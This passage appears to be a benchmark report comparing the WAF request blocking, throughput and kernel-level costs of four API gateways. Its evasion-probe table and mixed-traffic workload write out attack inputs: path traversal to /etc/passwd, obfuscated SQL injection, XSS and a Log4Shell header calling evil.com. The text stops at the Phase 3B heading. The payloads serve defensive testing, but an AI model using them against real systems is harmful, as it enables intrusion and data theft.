# Ingress WAF Guard Comparison (`waf_lite`)

Neutral Linux-native benchmark and multi-gateway audit of inline ingress WAF / request-blocker inspection on an isolated dual-KVM `tc netem` testbed (`velda-gw` <-> `velda-obs`) with an in-memory multi-worker `nginx/1.24.0` origin (`:8081`).

- **Binary & Build Provenance**: Aurora evaluated from commit `ed52e63` (`aurora-gateway` ABI v9, sha256 `954a1c846e5b`, `aurora-control-worker` sha256 `521ba690c232`). Peer binaries/packages: Apache APISIX `3.21.0` (installed on `bench-clean`), Kong Enterprise `3.16.0.4` Free Mode (`sha256 8d4ffa47d285`), and HAProxy `3.4.9` (`sha256 1686fd87858c`).
- **Origin Headroom Verification (`127.0.0.1:8081`)**: Standalone `wrk -t4 -c256` against the origin returned `258,967.6 RPS` on clean GET, `153,236.0 RPS` on 16 KB JSON POST, and `114,444.7 RPS` on 32 KB POST with `0` socket errors and `0` non-2xx responses.
- **VM Snapshot Isolation**: Every gateway suite started from a fresh `virsh snapshot-revert velda-gw bench-clean` with deterministic `tc prio + netem` re-applied on `enp1s0`; all 32 benchmark entries recorded `0` client socket errors.

---

## 0. Native WAF / Request-Blocker Capability Audit

| Candidate Gateway | Native WAF / Request-Blocker Capability | Inspected Surfaces & Anti-Evasion Scope |
|---|---|---|
| Aurora Edge (`waf_lite`) | **Supported (built-in `waf_lite` pre-route ingress guard)** | Zero-regex compiled DFA (`AhoCorasickKind::DFA`, `ascii_case_insensitive`) + SSE2 16-byte SIMD byte classifier in `NGX_HTTP_ACCESS_PHASE`; inspects `path`, `query`, pre-hashed `inspect_headers` allowlist (`user-agent`, `cookie`, `referer`, `x-forwarded-for`), and zero-copy/static `.bss` `body[..32768]` (`application/x-www-form-urlencoded` `+` decode). Two-stage anti-evasion: lazy percent-decode (up to 3 passes + `NUL` strip, skipped when `%`/`+`/`NUL` absent) -> Stage A, then lazy compaction for MySQL `/*!...*/` unwrap, bounded SQL comment stripping (`/*...*/`, `--`, `#`), whitespace folding (`\v`/`\f`), and `\`->`/` path normalization -> Stage B using stack (`<= 1 KiB`) or 32 KiB per-worker TLS scratch buffer. |
| Apache APISIX `3.21.0` | **Partial (`uri-blocker` URI-only regex)** | `apisix/plugins/uri-blocker.lua` runs `ngx.re.find(ctx.var.request_uri, ..., "jo")` with `case_insensitive: true` in `rewrite` phase (`rejected_code: 403`). Inspects raw un-decoded `request_uri` only: does **not** inspect HTTP headers or request bodies and performs no percent-decoding, backslash normalization, or SQL comment stripping. (`chaitin-waf` requires an external SafeLine daemon; `ua-restriction`/`referer-restriction` match single headers only.) |
| Kong `3.16.0.4` (Free Mode) | **Supported (`injection-protection` built-in plugin in Free Mode)** | Package inspection and live execution confirm `injection-protection` runs natively in Kong Free Mode without a license (`enforcement_mode: block`, `error_status_code: 403`, `locations: [path_and_query, headers, body]`, `custom_injections` PCRE regex). Unescapes path segments once (`unescape_uri`), inspects query param names/values, all request headers, and `kong.request.get_raw_body()`. Performs no multi-pass percent decoding, backslash normalization, or SQL comment stripping. (Native ATC `expressions` router inspects path, named query keys, and headers only, with no body access.) |
| HAProxy `3.4.9` | **Supported (native `http-request deny` ACLs + `http-buffer-request`)** | Native frontend ACLs with `option http-buffer-request` and `tune.bufsize 65536` matching `path,url_dec,lower`, `query,url_dec(1),lower`, 4 `hdr(...)` fetches (`user-agent`, `cookie`, `referer`, `x-forwarded-for`, each with `url_dec,lower`), and `req.body,url_dec(1),lower` via `-m reg` (`deny_status 403`). Performs single-pass URL decoding (`+`->space via `url_dec(1)` on query/body) and case folding; performs no multi-pass percent decoding, backslash-to-slash mapping, or SQL comment stripping. |

All four candidates provide a native built-in request-blocking mechanism without custom Lua scripts or external WAF daemons and are benchmarked across every phase below. Because Apache APISIX `uri-blocker` inspects `ctx.var.request_uri` only, it does not read or scan HTTP headers or POST bodies in Phases 2, 3A, 3B, 4A, 4B, and 4C.

---

## 1. Environment & Native Gateway Configuration Matrix

- **Host & Guest Compute**: Linux `6.8.0-147-generic` `x86_64`, `11th Gen Intel(R) Core(TM) i5-11400H @ 2.70GHz`, `4` vCPUs per VM (`velda-gw` SUT at `192.168.122.10`, `velda-obs` Load + Origin at `192.168.122.20`), `wrk debian/4.1.0-4build2 [epoll] Copyright (C) 2012 Will Glozer`.
- **`tc netem` Shaping (`velda-gw` `enp1s0`)**: SSH `:22` unshaped (`1:1`), WAN `:8080` (`1:2`, `6 ms +/- 1.5 ms` normal, `0.02%` loss), Origin `:8081` (`1:3`, `1.5 ms +/- 0.3 ms` normal).
- **Concurrency & Telemetry Isolation**: Phase 1, Phase 2, and Phase 4A use `wrk -t4 -c512`; Phase 1B, Phase 3A, Phase 3B, Phase 4B, and Phase 4C use `wrk -t4 -c256`. Each phase runs isolated `Pass 1` (`3 x 8s` median + `/proc`), `Pass 2` (`8s` hardware PMU `:u/:k`), and `Pass 3` (`6s` syscall + `irq:softirq_entry` tracepoints).

| Metric | Aurora Edge (`waf_lite`) | Apache APISIX `3.21.0` | Kong `3.16.0.4` (Free) | HAProxy `3.4.9` |
|---|---:|---:|---:|---:|
| Binary / Runtime | Static `aurora-gateway` (`nginx/1.30.4`, commit `ed52e63`, ABI v9, sha256 `954a1c846e5b`) + `aurora-control-worker` (`521ba690c232`) | `openresty` / `3.21.0` standalone YAML data-plane (`radixtree_uri`) | `kong-enterprise-edition` `Kong Enterprise 3.16.0.4` (Free Mode, `KONG_DATABASE=off`, sha256 `8d4ffa47d285`) | Static `HAProxy version 3.4.9-ab5581f 2026/11/26 - https://haproxy.org/` (`sha256 1686fd87858c`) |
| Worker / Concurrency Tuning | `worker_processes 4`, `worker_cpu_affinity auto`, `use epoll`, `reuseport`, `worker_connections 16384`, `multi_accept on`, `access_log off`, `keepalive 512` | `worker_processes 4`, `enable_cpu_affinity: true`, `enable_reuseport: true`, `worker_connections 16384`, `enable_access_log: false`, `keepalive: 512` | `KONG_NGINX_WORKER_PROCESSES=4`, `WORKER_CPU_AFFINITY=auto`, `reuseport`, `WORKER_CONNECTIONS=16384`, `PROXY_ACCESS_LOG=off`, `LOG_LEVEL=error`, `KEEPALIVE_POOL_SIZE=512` | `nbthread 4`, `cpu-map auto:1/1-4 0-3`, `bind :8080 shards by-thread`, `maxconn 65536`, `no log`, `http-reuse always`, `server maxconn 512 pool-max-conn 512` |
| Body Buffer Tuning | `client_body_buffer_size 128k`, `client_max_body_size 1m` (32 KiB bodies stay in RAM) | `client_body_buffer_size 128k`, `client_max_body_size 1m` (32 KiB bodies stay in RAM) | `KONG_NGINX_HTTP_CLIENT_BODY_BUFFER_SIZE=128k`, `CLIENT_MAX_BODY_SIZE=1m` (32 KiB bodies stay in RAM) | `tune.bufsize 65536`, `option http-buffer-request` in WAF phases (`option splice-auto` in P1/P1B raw phases) |
| Native WAF / Blocker Config | `waf_lite`: `patterns: ["../", "union select", "<script", "${jndi:"]`, `inspect_headers: ["user-agent", "cookie", "referer", "x-forwarded-for"]`, `max_body_bytes: 32768` | `uri-blocker`: `block_rules` covering `../`, `union select` (`\s`/`%20`/`+`), `<script`, `${jndi:`, `case_insensitive: true`, `rejected_code: 403` | `injection-protection`: `enforcement_mode: block`, `error_status_code: 403`, `locations: [path_and_query, headers, body]`, `custom_injections` case-insensitive PCRE covering `../`, `union select` (`\s`/`+`/`%20`), `<script`, `${jndi:` | 7 `acl waf_hit` rules (`path,url_dec,lower`, `query,url_dec(1),lower`, 4 `hdr(...),url_dec,lower`, `req.body,url_dec(1),lower`) `-m reg` covering `../`, `union[[:space:]]+select`, `<script`, `${jndi:`, `http-request deny deny_status 403` |
| Origin Target (`velda-obs:8081`) | `nginx/1.24.0` (`4` workers, `reuseport`, `client_body_buffer_size 128k`, `return 200 "ok"`, `access_log off`); standalone verified `258,967.6 RPS` GET, `153,236.0 RPS` 16 KB POST, `114,444.7 RPS` 32 KB POST (`0` errors) | Identical `nginx/1.24.0` in-memory origin on `192.168.122.20:8081` | Identical `nginx/1.24.0` in-memory origin on `192.168.122.20:8081` | Identical `nginx/1.24.0` in-memory origin on `192.168.122.20:8081` |

---

## 2. Phase 1 — Baseline Raw Proxy (WAF Disabled, Clean GET)

Workload: `GET /api/v1/items?page=1&sort=name` (`wrk -t4 -c512`), WAF / blocker plugins completely disabled (`0` non-2xx responses across all four gateways).

| Metric | Aurora Edge (`waf_lite`) | Apache APISIX `3.21.0` | Kong `3.16.0.4` (Free) | HAProxy `3.4.9` |
|---|---:|---:|---:|---:|
| **1. Primary Dataplane Throughput & Latency (`:8080`, 3 x `8s` Median)** | | | | |
| Throughput (`req/s`) | **52,468.2** | **35,458.9** | **30,833.5** | **46,688.1** |
| Latency P50 (`ms`) | 9.48 | 14.27 | 15.94 | 10.60 |
| Latency P90 (`ms`) | 12.47 | 18.01 | 21.21 | 14.16 |
| Latency P99 (`ms`) | 15.90 | 22.92 | 28.68 | 18.20 |
| Socket Errors (`3 x 8s`) | 0 | 0 | 0 | 0 |
| **2. Memory Footprint & Host CPU (`Pass 1`, `/proc`)** | | | | |
| Process RSS (`MiB`) | 65.0 | 235.4 | 1,447.9 | 40.8 |
| Guest CPU User / Sys / SoftIRQ (`%`) | 12.1% / 28.1% / 18.5% | 33.5% / 29.8% / 15.2% | 38.8% / 27.4% / 15.0% | 19.5% / 29.1% / 18.4% |
| KVM Host CPU Steal (`%st`) | 13.04% | 12.80% | 11.76% | 12.99% |
| VFS `/proc/io` `syscr / syscw` per req | 0.00 / 2.01 | 0.00 / 2.00 | 0.00 / 2.00 | 0.00 / 0.00 |
| **3. Hardware PMU Microarchitecture (`Pass 2`, `8s` Isolated)** | | | | |
| `cycles / req` | 115,080.8 | 239,953.8 | 270,825.2 | 155,171.8 |
| `instructions / req` | 62,722.7 | 123,645.0 | 141,407.4 | 88,823.0 |
| `user / kernel` insns/req | 17,104 / 47,341 | 64,125 / 54,762 | 78,793 / 56,743 | 37,313 / 50,851 |
| `IPC` (`insn / cycle`) | 0.545 | 0.515 | 0.522 | 0.572 |
| Kernel Cycles Share (`cycles:k %`) | 79.87% | 54.12% | 50.65% | 66.37% |
| Branch Miss Rate (`%`) | 1.39% | 1.62% | 1.71% | 1.03% |
| L1-dcache Load Miss Rate (`%`) | 10.68% | 13.84% | 13.60% | 8.85% |
| **4. Kernel Syscalls & SoftIRQ Tracepoints (`Pass 3`, `6s` Isolated)** | | | | |
| `raw_syscalls / req` | 4.98 | 4.76 | 4.80 | 4.31 |
| `epoll_wait / req` | 0.31 | 0.04 | 0.03 | 0.19 |
| `read / recv* / req` | 1.86 | 1.88 | 1.88 | 1.86 |
| `write* / send* / req` | 1.87 | 1.88 | 1.88 | 1.86 |
| `futex` syscalls (`6s`) | 0 | 0 | 0 | 0 |
| `mmap/munmap/brk` (`6s`) | 0 | 5 | 12 | 0 |
| `irq:softirq_entry / req` | 1.23 | 1.69 | 1.99 | 1.24 |

**Sources of Measurement Variance / Error (Phase 1):**
- **Host CPU Steal & VFS vs Socket Syscall Accounting**: Guest KVM steal remained between `13.04%` (Aurora, `52,468.2 RPS`), `12.80%` (APISIX, `35,458.9 RPS`), `11.76%` (Kong, `30,833.5 RPS`), and `12.99%` (HAProxy, `46,688.1 RPS`). Under `/proc/<pid>/io`, HAProxy reports `0.00 / 0.00` `syscr/syscw` per request because its data loop uses `recvfrom`/`sendto` (counted in `Pass 3` tracepoints at `1.86` read/recv and `1.86` write/send per req), whereas NGINX-based gateways (Aurora, APISIX, Kong) mix `recvfrom` with `writev` (which increments `syscw`).

---

## 3. Phase 1B — Baseline Raw 32 KB POST (WAF Disabled)

Workload: `POST /api/v1/events` with identical `32,768 B` request bodies (`wrk -t4 -c256`, `Content-Type: text/plain`), WAF / blocker plugins completely disabled (`0` non-2xx responses across all four gateways). Establishes each gateway's uninspected 32 KB wire-forwarding floor for Phase 3B delta isolation.

| Metric | Aurora Edge (`waf_lite`) | Apache APISIX `3.21.0` | Kong `3.16.0.4` (Free) | HAProxy `3.4.9` |
|---|---:|---:|---:|---:|
| **1. Primary Dataplane Throughput & Latency (`:8080`, 3 x `8s` Median)** | | | | |
| Throughput (`req/s`) | **21,802.6** | **18,371.2** | **17,127.9** | **20,712.5** |
| Latency P50 (`ms`) | 11.46 | 13.58 | 14.66 | 12.02 |
| Latency P90 (`ms`) | 14.94 | 17.59 | 18.45 | 15.98 |
| Latency P99 (`ms`) | 18.69 | 23.33 | 25.75 | 20.25 |
| Socket Errors (`3 x 8s`) | 0 | 0 | 0 | 0 |
| **2. Memory Footprint & Host CPU (`Pass 1`, `/proc`)** | | | | |
| Process RSS (`MiB`) | 65.5 | 235.3 | 1,438.3 | 41.0 |
| Guest CPU User / Sys / SoftIRQ (`%`) | 9.0% / 26.3% / 21.1% | 22.8% / 27.8% / 18.7% | 26.7% / 28.9% / 17.6% | 13.8% / 26.3% / 18.5% |
| KVM Host CPU Steal (`%st`) | 14.56% | 14.64% | 14.70% | 14.40% |
| VFS `/proc/io` `syscr / syscw` per req | 0.00 / 2.01 | 0.00 / 2.00 | 0.00 / 2.00 | 0.01 / 0.00 |
| **3. Hardware PMU Microarchitecture (`Pass 2`, `8s` Isolated)** | | | | |
| `cycles / req` | 300,017.9 | 428,009.2 | 473,778.1 | 308,533.2 |
| `instructions / req` | 140,584.1 | 184,604.8 | 212,298.0 | 141,252.1 |
| `user / kernel` insns/req | 23,965 / 122,759 | 65,391 / 118,991 | 84,775 / 125,134 | 39,708 / 104,766 |
| `IPC` (`insn / cycle`) | 0.469 | 0.431 | 0.448 | 0.458 |
| Kernel Cycles Share (`cycles:k %`) | 87.18% | 64.98% | 61.04% | 76.11% |
| Branch Miss Rate (`%`) | 1.45% | 1.86% | 2.04% | 1.25% |
| L1-dcache Load Miss Rate (`%`) | 16.92% | 17.76% | 17.25% | 21.44% |
| **4. Kernel Syscalls & SoftIRQ Tracepoints (`Pass 3`, `6s` Isolated)** | | | | |
| `raw_syscalls / req` | 6.97 | 6.74 | 6.63 | 4.71 |
| `epoll_wait / req` | 0.30 | 0.15 | 0.11 | 0.29 |
| `read / recv* / req` | 2.82 | 2.82 | 2.78 | 1.90 |
| `write* / send* / req` | 1.87 | 1.86 | 1.84 | 1.89 |
| `futex` syscalls (`6s`) | 0 | 0 | 0 | 0 |
| `mmap/munmap/brk` (`6s`) | 10,383 | 19 | 0 | 0 |
| `irq:softirq_entry / req` | 2.19 | 2.39 | 2.55 | 2.17 |

**Sources of Measurement Variance / Error (Phase 1B):**
- **TCP Wire Bandwidth & In-RAM Body Forwarding**: Forwarding `32,768 B` POST payloads across both virtual NIC legs (`velda-obs -> velda-gw -> velda-obs:8081`) under `tc netem` establishes the raw forwarding ceiling at `21,802.6 RPS` (Aurora, `140,584.1 insns/req`), `18,371.2 RPS` (APISIX, `184,604.8 insns/req`), `17,127.9 RPS` (Kong, `212,298.0 insns/req`), and `20,712.5 RPS` (HAProxy with `option splice-auto`, `141,252.1 insns/req`). With `client_body_buffer_size 128k` (Aurora/APISIX/Kong) and `tune.bufsize 65536` (HAProxy), zero disk temp-file spills occurred (`RSS` stayed flat across Pass 1). KVM steal ranged from `14.40%` to `14.70%`.

---

## 4. Phase 2 — Production Mixed Traffic (95% Clean + 5% Attack) & 12-Vector Evasion Probe

Workload (`wrk -t4 -c512`, 100-slot deterministic rotation per thread):
- `70%` clean `GET /api/v1/items?page=1&sort=name` with realistic `User-Agent`, `Cookie`, `Referer`, and `X-Forwarded-For` headers.
- `25%` clean `POST /api/v1/events` with a `1,980 B` JSON body containing uppercase keys (`eventId`, `userId`, `Authorization`, `TenantName`, `ProductName`).
- `5%` syntactically valid attack requests rotating across double-encoded path traversal (`%252e%252e%252f`), comment-obfuscated SQLi (`UNION%2F*evasion*%2FSELECT`), comment-wrapped XSS (`/*<script>alert(1)</script>*/`), Log4Shell `User-Agent` (`${jndi:...}`), and form-urlencoded POST SQLi (`q=1+UNION+SELECT+1`).

### 4.1 Primary Dataplane (`:8080`), Hardware PMU & Kernel Impact

| Metric | Aurora Edge (`waf_lite`) | Apache APISIX `3.21.0` | Kong `3.16.0.4` (Free) | HAProxy `3.4.9` |
|---|---:|---:|---:|---:|
| **1. Primary Dataplane Throughput & Latency (`:8080`, 3 x `8s` Median, vs P1 Raw)** | | | | |
| Throughput (`req/s`) | **47,139.8** (-10.2%) | **30,821.8** (-13.1%) | **18,708.3** (-39.3%) | **38,172.3** (-18.2%) |
| Latency P50 (`ms`) | 10.52 (+11.0%) | 16.42 (+15.1%) | 24.94 (+56.5%) | 12.98 (+22.5%) |
| Latency P90 (`ms`) | 14.10 (+13.1%) | 20.23 (+12.3%) | 38.94 (+83.6%) | 17.91 (+26.5%) |
| Latency P99 (`ms`) | 18.12 (+14.0%) | 25.05 (+9.3%) | 88.68 (+209.2%) | 22.32 (+22.6%) |
| Blocked `403` Share (`%` of `3 x 8s` reqs) | **5.00%** (56,848 / 1,137,089) | **1.00%** (7,468 / 746,993) | **3.00%** (13,570 / 452,234) | **3.00%** (27,867 / 929,044) |
| Socket Errors (`3 x 8s`) | 0 | 0 | 0 | 0 |
| **2. Memory Footprint & Host CPU (`Pass 1`, `/proc`)** | | | | |
| Process RSS (`MiB`) | 69.6 (+7.1%) | 235.9 (+0.2%) | 1,276.1 (-11.9%) | 56.1 (+37.4%) |
| Guest CPU User / Sys / SoftIRQ (`%`) | 17.0% / 31.5% / 17.5% | 34.2% / 30.2% / 15.6% | 47.7% / 23.0% / 13.0% | 25.7% / 31.2% / 16.5% |
| KVM Host CPU Steal (`%st`) | 13.48% | 12.96% | 8.62% | 13.06% |
| VFS `/proc/io` `syscr / syscw` per req | 0.00 / 1.96 | 0.00 / 1.99 | 0.00 / 1.98 | 0.00 / 0.00 |
| **3. Hardware PMU Microarchitecture (`Pass 2`, `8s` Isolated)** | | | | |
| `cycles / req` | 141,695.4 (+23.1%) | 261,351.5 (+8.9%) | 554,286.4 (+104.7%) | 187,580.6 (+20.9%) |
| `instructions / req` | 86,468.3 (+37.9%) | 131,527.0 (+6.4%) | 316,122.2 (+123.6%) | 126,037.5 (+41.9%) |
| `user / kernel` insns/req | 35,635 / 51,295 | 69,024 / 57,871 | 183,734 / 118,281 | 67,547 / 54,050 |
| `IPC` (`insn / cycle`) | 0.610 | 0.503 | 0.570 | 0.672 |
| Kernel Cycles Share (`cycles:k %`) | 73.47% (-6.40 pp) | 53.76% (-0.36 pp) | 43.57% (-7.08 pp) | 60.96% (-5.42 pp) |
| Branch Miss Rate (`%`) | 1.35% (-0.04 pp) | 1.55% (-0.07 pp) | 2.07% (+0.36 pp) | 0.99% (-0.05 pp) |
| L1-dcache Load Miss Rate (`%`) | 9.02% (-1.66 pp) | 14.61% (+0.76 pp) | 10.51% (-3.10 pp) | 8.18% (-0.68 pp) |
| **4. Kernel Syscalls & SoftIRQ Tracepoints (`Pass 3`, `6s` Isolated)** | | | | |
| `raw_syscalls / req` | 5.18 (+3.9%) | 5.15 (+8.2%) | 5.21 (+8.6%) | 3.93 (-8.7%) |
| `epoll_wait / req` | 0.18 | 0.04 | 0.02 | 0.11 |
| `read / recv* / req` | 2.05 | 2.09 | 2.08 | 1.80 |
| `write* / send* / req` | 1.82 | 1.85 | 1.85 | 1.79 |
| `futex` syscalls (`6s`) | 0 | 0 | 0 | 0 |
| `mmap/munmap/brk` (`6s`) | 0 | 6 | 6,176 | 0 |
| `irq:softirq_entry / req` | 1.20 | 1.89 | 2.80 | 1.31 |

### 4.2 Domain Probe — 12 Evasion Vectors & 3 Clean Controls (Raw HTTP/1.1 Sockets)

Executed independently from `velda-obs` over raw TCP sockets (preserving literal path traversal, invalid `%` escapes, and `%00` NUL bytes without client normalization) prior to Phase 2 load warmup.

| Metric | Aurora Edge (`waf_lite`) | Apache APISIX `3.21.0` (`uri-blocker`) | Kong `3.16.0.4` (`injection-protection`) | HAProxy `3.4.9` (Native ACLs) |
|---|---:|---:|---:|---:|
| **1. 12 Adversarial Evasion Vectors (Expected: Blocked `403` / `400`)** | | | | |
| `V01` Path Traversal: `GET /static/../../etc/passwd` | `400` Rejected (Parser) | `400` Rejected (Parser) | `400` Rejected (Parser) | **`403` Blocked (WAF)** |
| `V02` Double Percent-Encode: `GET /static/%252e%252e%252fetc/passwd` | **`403` Blocked (WAF)** | `200` Leaked | `200` Leaked | `200` Leaked |
| `V03` Nested Percent Smuggle: `GET /static/%%32%65%%32%65%%32%66etc/passwd` | `400` Rejected (Parser) | `400` Rejected (Parser) | `400` Rejected (Parser) | `400` Rejected (Parser) |
| `V04` Backslash Traversal: `GET /static/..%5cetc%5cpasswd` | **`403` Blocked (WAF)** | `200` Leaked | `200` Leaked | `200` Leaked |
| `V05` NUL-Byte Traversal: `GET /static/%2e%00%2e/etc/passwd` | `400` Rejected (Parser) | `400` Rejected (Parser) | `400` Rejected (Parser) | `400` Rejected (Parser) |
| `V06` SQLi Encoded Comment: `GET /items?id=1+UNION%2F*evasion*%2FSELECT+1` | **`403` Blocked (WAF)** | `200` Leaked | `200` Leaked | `200` Leaked |
| `V07` SQLi Inline Comment: `GET /items?id=1+UNION/*$*/SELECT+1` | **`403` Blocked (WAF)** | `200` Leaked | `200` Leaked | `200` Leaked |
| `V08` SQLi MySQL Versioned: `GET /items?id=1+/*!50000UNION*/+/*!50000SELECT*/+1` | **`403` Blocked (WAF)** | `200` Leaked | `200` Leaked | `200` Leaked |
| `V09` SQLi Vertical Tab: `GET /items?id=1+UNION%0bSELECT+1` | **`403` Blocked (WAF)** | `200` Leaked | **`403` Blocked (WAF)** | **`403` Blocked (WAF)** |
| `V10` XSS Comment-Wrapped: `GET /search?q=/*<script>alert(1)</script>*/` | **`403` Blocked (WAF)** | **`403` Blocked (WAF)** | **`403` Blocked (WAF)** | **`403` Blocked (WAF)** |
| `V11` Log4Shell Header: `GET /ok` (`User-Agent: ${jndi:ldap://evil.com/a}`) | **`403` Blocked (WAF)** | `200` Leaked | **`403` Blocked (WAF)** | **`403` Blocked (WAF)** |
| `V12` Form POST SQLi: `POST /login` (`q=1+UNION+SELECT+1`) | **`403` Blocked (WAF)** | `200` Leaked | **`403` Blocked (WAF)** | **`403` Blocked (WAF)** |
| **2. 3 Clean Controls (Expected: Passed `200`)** | | | | |
| `C01` Clean Control GET: `GET /api/v1/items?page=1&sort=name` (+ 4 headers) | `200` Passed | `200` Passed | `200` Passed | `200` Passed |
| `C02` Clean Control POST: `POST /api/v1/events` (`2 KB` uppercase-key JSON) | `200` Passed | `200` Passed | `200` Passed | `200` Passed |
| `C03` Clean Control Query: `GET /items?a=/*&id=union+hello&b=*/` | `200` Passed | `200` Passed | `200` Passed | `200` Passed |
| **3. Aggregate Detection & False-Positive Totals** | | | | |
| Blocked at WAF Layer (`403`) | **9 / 12** | **1 / 12** | **4 / 12** | **5 / 12** |
| Rejected at HTTP Parser Layer (`400`) | 3 / 12 | 3 / 12 | 3 / 12 | 2 / 12 |
| Total Attacks Prevented (`403` + `400`) | **12 / 12** | **4 / 12** | **7 / 12** | **7 / 12** |
| Attacks Leaked to Origin (`200`) | **0 / 12** | **8 / 12** | **5 / 12** | **5 / 12** |
| Clean Controls Passed (`200`) | 3 / 3 | 3 / 3 | 3 / 3 | 3 / 3 |

**Sources of Measurement Variance / Error (Phase 2):**
- **Early-Block Short-Circuit vs Upstream Forwarding Mix**: Each candidate blocked a different fraction of the `5%` attack traffic in `wrk_p2_waf.lua`—Aurora `5.00%` (`47,139.8 RPS`, `-10.2%` vs P1), HAProxy `3.00%` (`38,172.3 RPS`, `-18.2%`), Kong `3.00%` (`18,708.3 RPS`, `-39.3%`), and APISIX `1.00%` (`30,821.8 RPS`, `-13.1%`). Requests blocked with `403` skip the `1.5 ms` origin leg (`:8081`), while leaked attack requests incur full upstream proxy round-trips.
- **Parser-Layer `400` vs WAF-Layer `403` Separation**: In the 15-vector probe, NGINX-based gateways (Aurora, APISIX, Kong) reject `V01` (dot-dot above root), `V03` (`%%32` invalid percent escape), and `V05` (`%00` NUL byte) in the core HTTP URI parser (`400 Bad Request`) before plugin phases run; HAProxy's HTTP parser rejects `V03` and `V05` (`400`) while matching `V01` in its WAF ACL (`403`). Across the remaining 9 syntactically valid evasion vectors, Aurora `waf_lite` blocked `9/9` (`403`, `0` leaked, `3/3` clean `200`), Kong `injection-protection` and HAProxy blocked `4/9` (`5` leaked: `V02`, `V04`, `V06`, `V07`, `V08`), and APISIX `uri-blocker` blocked `1/9` (`8` leaked: `V02`, `V04`, `V06`–`V09`, `V11`, `V12`).
- **25% 2 KB POST Overhead vs P1 GET Baseline**: Phase 2 deltas against P1 reflect both WAF inspection and the `25%` 2 KB JSON POST payload mix (reading request bodies in Aurora, Kong, and HAProxy, whereas APISIX forwards bodies without Lua body inspection).

---

## 5. Phase 3 — Stress & Boundary Workloads

### 5.1 Phase 3A — Large Body Scan (`16 KB` Clean JSON POST, Uppercase Keys)

Workload: `POST /api/v1/events` (`wrk -t4 -c256`), `16,370 B` clean JSON body containing uppercase keys (`eventId`, `userId`, `Authorization`, `OrganizationId`, `OrderRecords`, `ProductName`, `CategoryCode`) and 4 standard HTTP headers (`0` non-2xx responses across all four gateways).

| Metric | Aurora Edge (`waf_lite`) | Apache APISIX `3.21.0` | Kong `3.16.0.4` (Free) | HAProxy `3.4.9` |
|---|---:|---:|---:|---:|
| **1. Primary Dataplane Throughput & Latency (`:8080`, 3 x `8s` Median, vs P1 Raw)** | | | | |
| Throughput (`req/s`) | **20,750.5** (-60.5%) | **19,094.9** (-46.1%) | **9,247.3** (-70.0%) | **14,974.3** (-67.9%) |
| Latency P50 (`ms`) | 12.00 (+26.6%) | 12.97 (-9.1%) | 26.68 (+67.4%) | 17.06 (+60.9%) |
| Latency P90 (`ms`) | 15.86 (+27.2%) | 17.41 (-3.3%) | 32.00 (+50.9%) | 22.36 (+57.9%) |
| Latency P99 (`ms`) | 21.00 (+32.1%) | 23.21 (+1.3%) | 46.85 (+63.4%) | 27.49 (+51.0%) |
| Socket Errors (`3 x 8s`) | 0 | 0 | 0 | 0 |
| **2. Memory Footprint & Host CPU (`Pass 1`, `/proc`)** | | | | |
| Process RSS (`MiB`) | 70.1 (+7.8%) | 240.4 (+2.2%) | 1,462.5 (+1.0%) | 38.0 (-7.0%) |
| Guest CPU User / Sys / SoftIRQ (`%`) | 26.6% / 25.4% / 17.8% | 24.9% / 28.2% / 17.7% | 57.4% / 12.7% / 13.2% | 40.1% / 18.7% / 15.4% |
| KVM Host CPU Steal (`%st`) | 13.68% | 14.40% | 9.34% | 10.84% |
| VFS `/proc/io` `syscr / syscw` per req | 0.00 / 2.01 | 0.00 / 2.00 | 0.00 / 2.01 | 0.01 / 0.00 |
| **3. Hardware PMU Microarchitecture (`Pass 2`, `8s` Isolated)** | | | | |
| `cycles / req` | 395,707.4 (+243.9%) | 401,895.8 (+67.5%) | 1,039,533.3 (+283.8%) | 558,157.4 (+259.7%) |
| `instructions / req` | 403,455.1 (+543.2%) | 182,957.8 (+48.0%) | 1,319,436.1 (+833.1%) | 758,142.7 (+753.5%) |
| `user / kernel` insns/req | 271,047 / 107,133 | 76,046 / 105,550 | 1,060,756 / 131,280 | 587,066 / 103,532 |
| `IPC` (`insn / cycle`) | 1.020 | 0.455 | 1.269 | 1.358 |
| Kernel Cycles Share (`cycles:k %`) | 59.77% (-20.10 pp) | 61.42% (+7.30 pp) | 32.66% (-17.99 pp) | 43.08% (-23.30 pp) |
| Branch Miss Rate (`%`) | 0.49% (-0.90 pp) | 1.68% (+0.06 pp) | 0.78% (-0.93 pp) | 0.26% (-0.77 pp) |
| L1-dcache Load Miss Rate (`%`) | 4.70% (-5.97 pp) | 16.41% (+2.57 pp) | 3.36% (-10.24 pp) | 4.77% (-4.08 pp) |
| **4. Kernel Syscalls & SoftIRQ Tracepoints (`Pass 3`, `6s` Isolated)** | | | | |
| `raw_syscalls / req` | 6.63 (+33.0%) | 6.68 (+40.4%) | 6.65 (+38.5%) | 4.44 (+3.0%) |
| `epoll_wait / req` | 0.20 | 0.15 | 0.05 | 0.21 |
| `read / recv* / req` | 2.73 | 2.79 | 2.81 | 1.89 |
| `write* / send* / req` | 1.83 | 1.86 | 1.87 | 1.87 |
| `futex` syscalls (`6s`) | 0 | 0 | 0 | 0 |
| `mmap/munmap/brk` (`6s`) | 4,178 | 2 | 7 | 0 |
| `irq:softirq_entry / req` | 2.39 | 2.33 | 5.19 | 3.52 |

**Sources of Measurement Variance / Error (Phase 3A):**
- **Body Inspection Scope Asymmetry**: APISIX `uri-blocker` (`19,094.9 RPS`, `182,957.8 insns/req`) inspects `ctx.var.request_uri` only and does not read or scan the 16 KB POST body. Among the three gateways inspecting full 16 KB bodies, Aurora `waf_lite` sustained `20,750.5 RPS` (`403,455.1 insns/req`, `RSS 70.1 MiB`, `futex = 0`, `mm = 4,178`) via its zero-copy case-insensitive Aho-Corasick fast path (uppercase JSON keys skip normalization/copying), HAProxy sustained `14,974.3 RPS` (`758,142.7 insns/req`), and Kong `injection-protection` sustained `9,247.3 RPS` (`1,319,436.1 insns/req`, `RSS 1,462.5 MiB`).
- **Baseline Reference Caveat**: Deltas in Section 5.1 compare `-c256` 16 KB POSTs against Phase 1 `-c512` 0-byte GETs and therefore bundle TCP payload transfer with body inspection; Section 5.2 isolates pure WAF scanning overhead against the dedicated `P1B` 32 KB raw POST baseline.

### 5.2 Phase 3B — Algorithmic DoS Stress (`32 KB` Adversarial POST: `####...`, `/*/*...`, `----...`)

